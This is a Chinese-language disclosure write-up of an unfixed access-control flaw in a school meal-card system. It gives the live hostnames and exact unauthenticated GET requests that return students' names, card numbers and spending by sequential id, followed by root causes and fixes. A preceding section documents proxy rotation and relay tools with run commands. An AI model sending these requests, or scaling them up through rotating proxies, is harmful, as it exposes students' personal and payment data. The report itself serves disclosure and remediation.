# 用户端越权漏洞（未修复）

> 2026-12 小食堂收入聚合验算见 [canteen_dec2026.md](canteen_dec2026.md)。该统计只保留聚合结果，不保存姓名、卡号、余额或单笔流水。

## 通用代理层

- [proxy_pool.py](../inner-security/proxy_pool.py)：Python 请求级代理池，支持每代理独立限速、失败轮转、指数退避重试；
- [proxy_relay.py](../inner-security/proxy_relay.py)：本地 HTTP 代理中转，把多个上游合并成一个代理入口，供不会并发/换代理的脚本直接使用；
- [v2n_okk.py](../inner-security/v2n_okk.py)：从本机 V2N 的 OKK 订阅生成多节点 sing-box 配置，并可启动本地多端口代理。

```powershell
# 1. 启动 V2N 的 OKK 节点（端口 21200 起）
python inner-security/v2n_okk.py --config C:\工作面\okk_run\config.json --start

# 2. 可选：把多节点合并成本地单代理
python inner-security/proxy_relay.py --listen 127.0.0.1:20888 --upstreams http://127.0.0.1:21200,http://127.0.0.1:21201
```

之后任何支持 HTTP 代理的脚本都可以直接使用 `http://127.0.0.1:20888`。Python 脚本如果需要请求级重试，可直接使用 `proxy_pool.ProxyPool`。

> 记录时间：2026-12-05
> 状态：**未修复**
> 漏洞验证测试范围：本人账号 + 相邻 2 个 ubyid，各取最少数据；没有遍历、没有保存他人数据

## 先说结论

卓优向日葵用户端的三个查询接口，**不登录、不带 Cookie 也能查**：

- 消费明细 `getCardConsume.ashx`
- 圈存/增款明细 `getCardBoard.ashx`
- 充值订单 `getServiceCharge.ashx`

它们只认 URL 里的 `ubyid`（学生账号）。`ubyid` 是连续数字，服务端不校验“当前登录人是不是这个 ubyid”

## 影响接口

| 接口 | 主机 | 能拿到什么 |
|---|---|---|
| `getCardConsume.ashx` | `sun.daoshaoshan.com` | 卡号、金额、地点、时间、终端号、消费后余额 |
| `getCardBoard.ashx` | `sun.daoshaoshan.com` | 卡号、金额、圈存机号、班级、年级、操作员 |
| `getServiceCharge.ashx` | `hntyyzpay.daoshaoshan.com` / `xrkpay.daoshaoshan.com` | 姓名、卡号、订单号、金额、支付时间、studentid/schoolid |

参数格式都一样：

```
?ubyid=<本人>&pageindex=1&num=1&conn=hntyyz
```

## 最小验证

以下请求都**没有带任何 Cookie**：

### 消费明细

```
GET http://sun.daoshaoshan.com/hntyyz/ashx/getCardConsume.ashx?ubyid=XXXXX&pageindex=1&num=1&conn=hntyyz
```

| ubyid | 结果 |
|---|---|
| 本人（对照） | 有数据 |
| 相邻值 A | 有数据，金额/时间与本人不同 |
| 相邻值 B | 有数据，金额/时间与本人不同 |
| 999999（不存在） | 0 条 |

### 充值订单

```
GET http://hntyyzpay.daoshaoshan.com/ashx/getServiceCharge.ashx?ubyid=XXXXX&pageindex=1&num=1&conn=hntyyz
```

| ubyid | 结果 |
|---|---|
| 本人（对照） | 有数据 |
| 相邻值 A | 有数据，含姓名 |
| 相邻值 B | 有数据，含姓名 |
| 999999（不存在） | 0 条 |

注意：`num=1` 对 `getServiceCharge` 不生效，一次请求就把对方全部订单返回了

### 圈存明细

`getCardBoard.ashx` 与消费接口同一台主机、同一套参数；本人账号无 Cookie 也能取  
出于隐私，没有再用相邻 ubyid 验证

## 影响

1. **全校学生消费/圈存/充值数据可按 ubyid 遍历**；
2. 充值订单直接带**姓名 + 卡号 + 订单号 + 金额**；
3. 接口走 HTTP，同一网络可嗅探；再结合“openid 即账号”的登录模型，拿到 openid 就能接管家长端；
4. 数据量足够做学生画像、消费轨迹、家庭充值习惯分析


## 根因

- 服务端用客户端传入的 `ubyid` 直接查库；
- 没有从 session/openid 反查当前账号；
- 没有校验“这个 ubyid 是否属于当前登录人”；
- `num` 无上限/部分接口不生效；
- 登录本身只靠 `conn` + `openid` 两个 Cookie，没有签名、没有 HttpOnly、没有 HTTPS

## 修复建议

按优先级：

1. **三个接口统一加鉴权**：从服务端 session/openid 取当前账号，忽略客户端 `ubyid`；
2. 如果业务必须传 `ubyid`，加签名或一次性 token，并校验归属；
3. `num` 强制上限，加频率限制；
4. 全站 HTTPS，Cookie 加 `Secure`、`HttpOnly`；
5. 错误页关掉详细堆栈（`customErrors=On`）；
6. 解绑改 POST + CSRF token；
7. 支付金额服务端校验，不要信前端 `amount`
